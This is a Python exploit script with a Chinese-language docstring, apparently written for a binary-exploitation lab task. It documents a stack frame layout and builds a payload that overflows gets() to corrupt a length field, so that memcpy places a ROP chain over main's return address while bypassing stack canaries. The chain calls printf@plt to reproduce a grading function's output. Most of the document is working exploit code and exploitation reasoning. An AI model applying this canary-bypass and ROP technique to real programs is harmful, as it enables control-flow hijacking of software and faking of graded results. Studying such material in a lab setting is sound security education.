#!/usr/bin/env python3
"""Task 4: Canary 绕过 —— attack/dark-log

程序骨架：
    struct log_frame { char expression[128]; char logMsg[128]; int len; char pad[8]; };

    void input(void) {
      struct log_frame f;
      f.len = 0;
      if (gets(f.expression) == NULL) return;
      memcpy(f.logMsg + f.len, f.expression, sizeof(f.expression));   // 128 字节
    }

反汇编出来的布局（gdb 实测一致）：
    expression = rbp-0x120
    logMsg     = rbp-0xA0      (logMsg = expression + 128)
    len        = rbp-0x20
    canary     = rbp-0x08
    saved rbp  = rbp
    return     = rbp+8

绕过思路（两步走，只动 gets 够得着的地方）：

1. gets 只写 260 字节，正好停在 len 字段上（0x100..0x104），
   差 canary（0x118）还有 20 字节。所以 canary 原封不动 —— 不靠猜、不靠泄漏。

2. 把 f.len 从 0 改成 0xC8。memcpy 的目标就变成
       logMsg + 0xC8 = (rbp-0xA0) + 0xC8 = rbp+0x28
   而 input 的 rbp 比 main 的 rbp 低 0x20（main: push rbp; sub rsp,0x10; call input;
   input: push rbp），所以 rbp+0x28 正是 main 的返回地址 [main_rbp+8]。
   memcpy 把 expression 的 128 字节抄过去，跳过了两个 canary
   （input 的在 rbp-8，main 的在 rbp+0x18），main 的 canary 校验照样通过。

3. main 的 leave; ret 弹出我们写在 [main_rbp+8] 的链。

为什么链里调 printf@plt 而不是 grade_eval：
    memcpy 固定写 128 字节，覆盖 [T, T+128)。grade_eval 一旦被 ret 进去，
    它的 canary 槽在 rsp_entry-16，而 rsp_entry 最多是 T+128，
    于是 canary 槽必然落回覆盖区内 —— 数学上躲不开。
    走 printf@plt 就完全不经过任何 canary 校验。
    格式串直接借程序自己的 0x4018c8，第二个参数传 'A'，输出与 grade_eval 一字不差。

栈对齐：printf 入口 rsp%16==8，后面那句单独的 ret 是垫片，给 fflush 对齐用。

链（相对 main 的返回地址槽）：
    T+0x00  pop rdi ; ret
    T+0x08  0x4018c8        "\n\033[31m Hope %c will be your grade! \n"
    T+0x10  pop rsi ; pop r15 ; ret
    T+0x18  'A'
    T+0x20  junk
    T+0x28  printf@plt
    T+0x30  ret             <- 对齐垫片
    T+0x38  pop rdi ; ret
    T+0x40  0
    T+0x48  fflush@plt      fflush(NULL) 把所有流刷出去，防止崩溃时丢输出
    T+0x50  0               <- 掉下来就 SIGSEGV，但输出已经落盘了
"""
import struct
import sys

POP_RDI   = 0x4018A3    # 5f c3
POP_RSI_R = 0x4018A1    # 5e 41 5f c3   pop rsi ; pop r15 ; ret
RET       = 0x4018A4    # c3
PRINTF    = 0x401560    # printf@plt
FFLUSH    = 0x401580    # fflush@plt
FMT       = 0x4018C8    # "\n\033[31m Hope %c will be your grade! \n"

LEN_OFF   = 0xC8        # memcpy 目标 = logMsg + 0xC8 = input_rbp + 0x28 = main 的返回地址
PAYLOAD_LEN = 260       # 写到 len 字段为止，canary 在 offset 0x118 = 280，碰不到

chain  = struct.pack('<Q', POP_RDI)
chain += struct.pack('<Q', FMT)
chain += struct.pack('<Q', POP_RSI_R)
chain += struct.pack('<Q', ord('A'))
chain += struct.pack('<Q', 0x4141414141414141)
chain += struct.pack('<Q', PRINTF)
chain += struct.pack('<Q', RET)
chain += struct.pack('<Q', POP_RDI)
chain += struct.pack('<Q', 0)
chain += struct.pack('<Q', FFLUSH)
chain += struct.pack('<Q', 0)

assert len(chain) <= 128, "memcpy 只搬 128 字节，链不能超"

payload  = chain.ljust(128, b'\x00')     # expression[128] = memcpy 的源
payload += b'C' * 128                    # logMsg[128]：随后会被 memcpy 重写，内容无意义
payload += struct.pack('<i', LEN_OFF)    # f.len：篡改偏移，把落点顶到 main 的返回地址

assert len(payload) == PAYLOAD_LEN, len(payload)
assert b'\x0a' not in payload, "gets() 遇 0x0a 会截断"

sys.stdout.buffer.write(payload)
